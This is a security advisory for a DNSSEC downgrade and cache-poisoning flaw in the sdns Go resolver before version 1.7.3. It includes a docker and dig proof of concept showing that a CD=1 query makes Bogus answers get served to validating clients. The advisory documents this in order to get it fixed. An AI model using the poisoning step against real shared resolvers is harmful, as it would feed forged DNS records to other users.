---
id: "ghsa-g5mh-6738-qgh9"
title: "GHSA-g5mh-6738-qgh9: sdns: CD-bit query poisons shared cache - Bogus records served to validating (CD=0) clients"
aliases:
  - "GHSA-g5mh-6738-qgh9"
  - "CVE-2026-85998"
order: 79738788
ghsa:
  id: "GHSA-g5mh-6738-qgh9"
  severity: "HIGH"
  published: "2026-12-11T17:58:38Z"
  modified: "2026-12-11T17:58:38Z"
  ecosystems:
    - "Go"
  packages:
    - "github.com/semihalev/sdns"
  cwes:
    - "CWE-345"
---

# GHSA-g5mh-6738-qgh9: sdns: CD-bit query poisons shared cache - Bogus records served to validating (CD=0) clients

| Field | Value |
| --- | --- |
| Advisory | GHSA-g5mh-6738-qgh9 |
| Aliases | CVE-2026-85998 |
| GitHub severity | HIGH |
| CVSS_V3 | `CVSS:3.1/AV:N/AC:L/PR:N/UI:N/S:U/C:N/I:H/A:N` |
| Weaknesses | [CWE-345](https://cwe.mitre.org/data/definitions/345.html) |
| Published | 2026-12-11T17:58:38Z |
| Modified | 2026-12-11T17:58:38Z |
| Reviewed by GitHub | 2026-12-11T17:58:38Z |
| Published by NVD | 2026-12-10T19:22:02Z |
| GitHub reviewed | true |
| OSV schema | 1.4.0 |

## Affected packages

Ranges list OSV events: a version is affected from each "introduced" version up to (not including) the next "fixed" version, or through "last_affected".

| Ecosystem | Package | Affected ranges | Last known affected |
| --- | --- | --- | --- |
| Go | github.com/semihalev/sdns | introduced 0, fixed 1.7.3 |  |

## Details

##### Summary

A validating sdns instance (dnssec = "on") does not isolate the DNSSEC validation state of cached data across the CD (Checking Disabled) bit. A single query with CD=1 for a Bogus (validation-failing) name causes sdns to cache the unvalidated answer and then serve it as NOERROR to subsequent CD=0 queries — which, per DNSSEC, must receive SERVFAIL.

The effect is a DNSSEC downgrade / cache-poisoning primitive: on any resolver shared by more than one client, a client that sends CD=1 (or an attacker able to send queries to the resolver) can suppress DNSSEC validation for other clients who did not ask for it.

##### Affected version

- Confirmed on sdns 1.7.2 (tested via the c1982/sdns:1.7.2 image).

##### PoC

Minimal validating config sdns.conf:

```
bind = ":53"
dnssec = "on"
# root trust anchors auto-bootstrap on first start
```

Start a fresh instance (cold cache):
```
docker run --rm -d --name sdns \
-p 127.0.0.1:1053:53/udp -p 127.0.0.1:1053:53/tcp \
-v "$PWD/sdns.conf:/sdns.conf:ro" c1982/sdns:1.7.2
sleep 6   # let trust anchors bootstrap
```

Test domain: dnssec-failed.org (Verisign's deliberately-Bogus DNSSEC test zone; brokendnssec.net reproduces identically).

Baseline — cold cache, CD=0 (proves sdns validates):
```
dig @127.0.0.1 -p 1053 dnssec-failed.org A +noall +comment
# → status: SERVFAIL      ✅ correctly rejects Bogus
```

Poisoning — fresh cold cache, CD=1 first, then CD=0:
```
# recreate the container to guarantee a cold cache, then:
dig @127.0.0.1 -p 1053 dnssec-failed.org A +cd  +noall +comment   # attacker/opt-out query
# → status: NOERROR       (expected: CD=1 suppresses SERVFAIL for THIS client)

dig @127.0.0.1 -p 1053 dnssec-failed.org A       +noall +comment   # victim, validating
# → status: NOERROR       ❌ BUG: must be SERVFAIL
```

#### Expected vs actual

| Query (same cold cache) | Expected | sdns 1.7.2 actual |
| --- | --- | --- |
| CD=0, Bogus name | SERVFAIL | SERVFAIL ✅ |
| CD=1, Bogus name (poison) | NOERROR (answer returned to this client) | NOERROR ✅ |
| CD=0, Bogus name (victim, after CD=1) | **SERVFAIL** | **NOERROR** ❌ |

The victim's answer is served from cache (countdown TTL, no re-validation).

#### Comparison — Knot Resolver 6.4.0 (correct behavior)

Identical procedure, same test domains:

| Query | Knot 6.4.0 |
| --- | --- |
| CD=1 (poison) | NOERROR (answer to the CD client) |
| CD=0 (victim) | **SERVFAIL** ✅ |


Knot validates regardless of CD, stores the Bogus verdict with the cache entry, returns the data only to the CD client, and still SERVFAILs validating clients. That's the target behavior.


##### Impact
- Security impact: defeats DNSSEC validation for validating clients. A Bogus answer (e.g. forged/tampered records that fail validation) accepted via CD=1 becomes cached and is then handed to CD=0 clients as if valid.
- Preconditions: the ability to send queries to the resolver (any client of a shared/open resolver), and a target name that is Bogus. No on-path position beyond being a client of the resolver is required.
- Roughly High in shared-resolver deployments; I'd suggest something like CVSS:3.1 AV\:N/AC\:L/PR\:N/UI\:N/S\:U/C\:N/I\:H/A\:N (integrity of DNS answers for third-party clients), adjust to your model.

## References

- WEB: <https://github.com/semihalev/sdns/security/advisories/GHSA-g5mh-6738-qgh9>
- ADVISORY: <https://nvd.nist.gov/vuln/detail/CVE-2026-85998>
- WEB: <https://github.com/semihalev/sdns/pull/505>
- WEB: <https://github.com/semihalev/sdns/commit/4a639ea607340658897f3b40a4fdd37001c34f9d>
- PACKAGE: <https://github.com/semihalev/sdns>
- WEB: <https://github.com/semihalev/sdns/releases/tag/v1.7.3>
